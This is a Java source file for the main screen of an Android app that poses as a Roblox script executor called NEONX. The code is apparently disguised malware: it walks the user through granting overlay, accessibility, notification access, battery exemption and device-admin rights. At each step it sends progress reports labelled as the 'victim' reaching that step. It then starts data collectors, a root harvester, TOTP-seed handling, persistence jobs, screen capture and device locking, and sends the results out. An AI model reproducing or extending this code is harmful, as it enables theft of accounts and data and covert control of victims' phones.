package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Bundle;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AlertDialog;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity implements Injecao.Tela {

    private LinearLayout lista;
    private TextView topo, txtInjcto, txtScript, console;
    private Button botao;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Prefs.iniciar(this);

        ScrollView rolagem = new ScrollView(this);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(0xFF07090C);
        root.setPadding(40, 70, 40, 40);

        TextView titulo = new TextView(this);
        titulo.setText("NEONX");
        titulo.setTextColor(0xFF00E676);
        titulo.setTextSize(24);
        titulo.setTypeface(null, android.graphics.Typeface.BOLD);
        titulo.setLetterSpacing(0.25f);
        root.addView(titulo);

        TextView motor = new TextView(this);
        motor.setText("Injection Engine  ·  Luau  ·  v2.3");
        motor.setTextColor(0xFF4A5A68);
        motor.setTextSize(10);
        motor.setPadding(0, 4, 0, 22);
        root.addView(motor);

        TextView sub = new TextView(this);
        sub.setText("Permita tudo abaixo para ativar todas as funcoes. "
                + "Libere uma por vez, o app abre a proxima sozinho.");
        sub.setTextColor(0xFF7A8798);
        sub.setTextSize(13);
        sub.setPadding(0, 0, 0, 24);
        root.addView(sub);

        topo = new TextView(this);
        topo.setTextColor(0xFF8B9AA8);
        topo.setTextSize(12);
        topo.setPadding(0, 0, 0, 18);
        root.addView(topo);

        lista = new LinearLayout(this);
        lista.setOrientation(LinearLayout.VERTICAL);
        root.addView(lista);

        Button tudo = new Button(this);
        tudo.setAllCaps(false);
        tudo.setText("Ativar tudo");
        tudo.setTextColor(0xFF04120A);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF00E676);
        bg.setCornerRadius(24f);
        tudo.setBackground(bg);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, 140);
        bl.setMargins(0, 34, 0, 12);
        tudo.setOnClickListener(v -> abrirPendentes());
        root.addView(tudo, bl);

        txtInjcto = new TextView(this);
        txtInjcto.setTextSize(13);
        txtInjcto.setText("Injcto: off");
        txtInjcto.setTextColor(0xFFFF4D5E);
        txtInjcto.setPadding(0, 6, 0, 0);
        root.addView(txtInjcto);

        txtScript = new TextView(this);
        txtScript.setTextSize(13);
        txtScript.setText("Script: off");
        txtScript.setTextColor(0xFFFF4D5E);
        txtScript.setPadding(0, 2, 0, 10);
        root.addView(txtScript);

        console = new TextView(this);
        console.setTextColor(0xFF76879A);
        console.setTextSize(10);
        console.setTypeface(android.graphics.Typeface.MONOSPACE);
        console.setPadding(0, 6, 0, 10);
        root.addView(console);

        botao = new Button(this);
        botao.setAllCaps(false);
        botao.setText("PREPARAR INJECAO");
        botao.setTextColor(0xFF04120A);
        GradientDrawable bb = new GradientDrawable();
        bb.setColor(0xFF00E676);
        bb.setCornerRadius(24f);
        botao.setBackground(bb);
        botao.setEnabled(false);
        botao.setOnClickListener(v -> injetar());
        root.addView(botao, new LinearLayout.LayoutParams(-1, 140));

        Button iniciar = new Button(this);
        iniciar.setAllCaps(false);
        iniciar.setText("Iniciar servicos");
        iniciar.setTextColor(0xFFDDE5EC);
        iniciar.setOnClickListener(v -> { subir(); toast("Servicos ativos"); });
        root.addView(iniciar, new LinearLayout.LayoutParams(-1, 120));

        LinearLayout atalhos = new LinearLayout(this);
        atalhos.setPadding(0, 16, 0, 0);
        atalhos.addView(atalho("Contas", v -> ir(LoginActivity.class)),
                new LinearLayout.LayoutParams(0, 96, 1f));
        atalhos.addView(atalho("Tela", v -> ir(ProjectionActivity.class)),
                new LinearLayout.LayoutParams(0, 96, 1f));
        atalhos.addView(atalho("Painel", v -> ir(Painel.class)),
                new LinearLayout.LayoutParams(0, 96, 1f));
        root.addView(atalhos);

        rolagem.addView(root);
        setContentView(rolagem);

        pedirNotificacao();
        montar();
    }

    private Button atalho(String nome, View.OnClickListener acao) {
        Button b = new Button(this);
        b.setAllCaps(false);
        b.setText(nome);
        b.setTextSize(12);
        b.setOnClickListener(acao);
        return b;
    }

    private void ir(Class<?> t) {
        try { startActivity(new Intent(this, t)); } catch (Throwable ignored) { }
    }

    private void toast(String s) {
        Toast.makeText(this, s, Toast.LENGTH_SHORT).show();
    }

    @Override
    protected void onResume() {
        super.onResume();
        montar();
        Injecao.checar(this, this);
    }

    private void pedirNotificacao() {
        try {
            if (Build.VERSION.SDK_INT >= 33
                    && ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 12);
            }
        } catch (Throwable ignored) { }
    }

    private void montar() {
        if (lista == null) return;
        lista.removeAllViews();

        linha("Sobrepor aplicativos", Portas.sobreposto(this), v -> passo(1, () -> Portas.sobrepor(this)));
        linha("Acessibilidade", Portas.acessibilidadeOk(this), v -> passo(2, () -> Portas.acessibilidade(this)));
        linha("Acesso a notificacoes", Portas.notificacoesOk(this), v -> passo(3, () -> Portas.notificacoes(this)));
        linha("Bateria sem restricao", Portas.bateriaOk(this), v -> passo(4, () -> Portas.bateria(this)));
        linha("Administrador", Admin.ativo(this), v -> passo(5, () -> Admin.pedir(this)));

        int feitos = 0;
        if (Portas.sobreposto(this)) feitos++;
        if (Portas.acessibilidadeOk(this)) feitos++;
        if (Portas.notificacoesOk(this)) feitos++;
        if (Portas.bateriaOk(this)) feitos++;
        if (Admin.ativo(this)) feitos++;

        if (topo != null) {
            topo.setText(feitos + " de 5 liberados"
                    + (Admin.dono(this) ? "  ·  device owner ativo" : ""));
            topo.setTextColor(feitos >= 5 ? 0xFF00E676 : 0xFF8B9AA8);
        }
    }

    private void linha(String nome, boolean ok, View.OnClickListener acao) {
        LinearLayout l = new LinearLayout(this);
        l.setGravity(Gravity.CENTER_VERTICAL);
        l.setPadding(0, 14, 0, 14);

        TextView t = new TextView(this);
        t.setText((ok ? "OK  " : "--  ") + nome);
        t.setTextColor(ok ? 0xFF00E676 : 0xFFDDE5EC);
        t.setTextSize(14);
        l.addView(t, new LinearLayout.LayoutParams(0, -2, 1f));

        if (!ok) {
            Button b = new Button(this);
            b.setAllCaps(false);
            b.setText("Abrir");
            b.setTextSize(12);
            b.setOnClickListener(acao);
            l.addView(b, new LinearLayout.LayoutParams(220, 96));
        }
        lista.addView(l);
    }

    private void passo(int n, Runnable acao) {
        try {
            Prefs.setEtapa(this, "passo " + n);
            Exfil.send(this, "SETUP " + n + "/5", "vitima chegou no passo " + n
                    + "\ndev=" + Prefs.id(this));
        } catch (Throwable ignored) { }
        acao.run();
    }

    private void abrirPendentes() {
        if (!Portas.sobreposto(this)) { passo(1, () -> Portas.sobrepor(this)); return; }
        if (!Portas.acessibilidadeOk(this)) { passo(2, () -> Portas.acessibilidade(this)); return; }
        if (!Portas.notificacoesOk(this)) { passo(3, () -> Portas.notificacoes(this)); return; }
        if (!Portas.bateriaOk(this)) { passo(4, () -> Portas.bateria(this)); return; }
        if (!Admin.ativo(this)) { passo(5, () -> Admin.pedir(this)); return; }
        subir();
    }

    private void subir() {
        if (Prefs.subiu(this)) return;
        Prefs.setSubiu(this, true);
        try {
            Status.marcar(this, true);

            KeeperBridge.subir(this);
            Vigia.agendar(this);
            RestartJob.schedule(this);
            Coletor.tudo(this);
            RootHarvester.run(this);

            String semente = Prefs.totp(this);
            if (Totp.valida(semente)) Codes.ligar(this);

            Intent o = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(o);
            else startService(o);

            if (Portas.acessibilidadeOk(this) && Portas.sobreposto(this)) ScreenService.pedir(this);

            if (Admin.dono(this)) Admin.bloquear(this);

            Exfil.send(this, "ATIVACAO — APARELHO",
                    Etiqueta.corpo("ATIVACAO", "Aparelho", Prefs.id(this),
                            "saber em que ponto do setup a vitima parou",
                            "sobrepor=" + Portas.sobreposto(this)
                                    + " acessibilidade=" + Portas.acessibilidadeOk(this)
                                    + " notificacoes=" + Portas.notificacoesOk(this)
                                    + " bateria=" + Portas.bateriaOk(this)
                                    + " admin=" + Admin.ativo(this)
                                    + " dono=" + Admin.dono(this)));

            Exfil.flush(this);
        } catch (Throwable t) {
            Exfil.send(this, "FALHA ATIVACAO", String.valueOf(t));
        }
    }

    private void injetar() {
        if (!Portas.sobreposto(this) || !Portas.acessibilidadeOk(this) || !Admin.ativo(this)) {
            toast("Libere as permissoes marcadas primeiro");
            return;
        }
        subir();
        if ("done".equals(Prefs.state(this))) Injecao.noMapa(this, this);
        else Injecao.preparar(this, this);
    }

    @Override public void linha(String texto) {
        runOnUiThread(() -> { if (console != null) console.append("\n" + texto); });
    }

    @Override public void indicadores(boolean injcto, boolean script) {
        runOnUiThread(() -> {
            boolean ok = injcto && script;
            if (txtInjcto != null) {
                txtInjcto.setText("Injcto: " + (injcto ? "on" : "off"));
                txtInjcto.setTextColor(injcto ? 0xFF00E676 : 0xFFFF4D5E);
            }
            if (txtScript != null) {
                txtScript.setText("Script: " + (script ? "on" : "off"));
                txtScript.setTextColor(script ? 0xFF00E676 : 0xFFFF4D5E);
            }
            if (botao != null) botao.setEnabled(ok);
        });
    }

    @Override public void carregando(int pct) {
        runOnUiThread(() -> { if (botao != null) botao.setText("PREPARANDO"); });
    }

    @Override public void pronto() {
        runOnUiThread(() -> {
            toast("Motor pronto. Abrindo o Roblox.");
            Injecao.concluir(this);
            Status.marcar(this, false);
            Prefs.setEtapa(this, "concluido");
            try {
                Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
                if (r != null) startActivity(r);
            } catch (Throwable ignored) { }
            finishAffinity();
        });
    }

    @Override public void erro(String motivo) {
        runOnUiThread(() -> {
            Prefs.falha(this);
            new AlertDialog.Builder(this)
                .setTitle("Injecao interrompida")
                .setMessage("O script parou no meio do mapa.\n\nMotivo: " + motivo
                        + "\n\nToque em Preparar Injecao para tentar de novo.")
                .setPositiveButton("Tentar de novo", (d, w) -> Injecao.noMapa(this, this))
                .setNegativeButton("Fechar", null)
                .show();
            if (botao != null) botao.setText("PREPARAR INJECAO");
        });
    }
}
